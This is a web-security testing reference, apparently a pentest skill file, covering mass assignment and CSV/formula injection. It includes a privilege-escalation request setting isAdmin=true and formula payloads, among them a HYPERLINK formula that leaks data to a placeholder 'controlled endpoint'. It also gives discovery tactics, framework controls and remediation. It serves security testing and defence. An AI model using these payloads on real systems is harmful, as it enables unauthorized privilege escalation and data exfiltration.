# Object & Data Injection — mass assignment, CSV/formula

## Mass Assignment (WSTG-INPV-20)

Exploit framework autobinding (HTTP params → object properties) to set a field the app never intended to expose via the API — privilege escalation via an extra parameter.

```http
POST /createUser
username=bob&password=supersecretpassword&email=bob@domain.test&isAdmin=true
```
If the framework binds `isAdmin` with no allow/deny-list, the user is created as an admin. Target property categories: permission fields (`is_admin`, `role`, `approved`), process-dependent fields (`balance`, `status`, `email_verified`), audit fields (`created_at`, `updated_at`).

**Black-box discovery**: bracket-syntax field names (`<input name="user[name]">`) signal an autobinding framework — probe a nonexistent attribute (`user[nonexistingattribute]`) and check whether the error leaks real attribute names. Cross-reference any `GET`-returned object representation for hidden fields:
```json
{"_id":12345,"username":"bob","age":38,"email":"bob@domain.test","isAdmin":false}
```
then retry the update/create endpoint with that field added. Diff higher-privileged role requests against lower-privileged ones — extra params in the privileged request are worth trying as the lower-privileged user. Wordlist brute force also works (sqlmap's `common-columns.txt`: `is_admin`, `isAdmin`, `admin`, `administrator`, `role`, ...).

Gray-box, verify these controls are in place:
```
Spring (Java):  binder.setAllowedFields([...]) / setDisallowedFields([...]), @ModelAttribute naming
Laravel (PHP):  $fillable / $guarded arrays on the Eloquent model
ASP.NET:        [Bind(Include=...)] / [Bind(Exclude=...)], ReadOnly fields, TryUpdateModel
```
Absence of an allow-list (preferred) or deny-list on a state-changing controller/model is the finding.

## CSV / Formula Injection (no official WSTG ID — corpus extension)

Get attacker-controlled data into a CSV export so a spreadsheet interprets a cell as a formula (data manipulation, or command execution via legacy DDE-class features).

Formula-triggering leading characters: `=` `+` `-` `@`, plus raw tab
(`0x09`)/CR (`0x0D`)/LF (`0x0A`), and full-width Unicode variants
(`＝ ＋ － ＠`) depending on locale.

```
=1+1
+1+1
-1+1
@SUM(1,1)
=HYPERLINK("http://your-controlled-endpoint/leak?test=1", "Click Me")
```
Use only a controlled/internal listener for the `HYPERLINK()` variant — never real external infra during testing. Find export surfaces first (user/transaction/audit reports, admin list exports, emailed attachments) and trace which untrusted fields (names, free-text notes, imported partner/webhook data) flow into them.

**Cell-breakout via separator/quote injection**: injecting a separator (`,`/`;`) and quote sequence can start a *new* cell mid-value, placing the dangerous prefix at the start of that new cell. Inspect the raw CSV text (not just the rendered spreadsheet) to confirm whether any cell boundary begins with a trigger char.

**Excel save/reopen regression** — reliability check for any proposed mitigation: export → open in Excel → save as CSV → close → reopen → recheck. Excel strips/normalizes quoting on save/reopen, defeating naive per-field quoting mitigations.

Remediation note: no universal-safe sanitization exists; the most Excel-resistant approach is prefixing a trigger-starting cell with a **tab character inside a quoted field** (`"\t=1+1"`) — tradeoff: the tab becomes part of the data for downstream programmatic CSV consumers.

## Prototype Pollution (no official WSTG ID — corpus extension)

Own skill: **`web-injection-prototype-pollution`**.
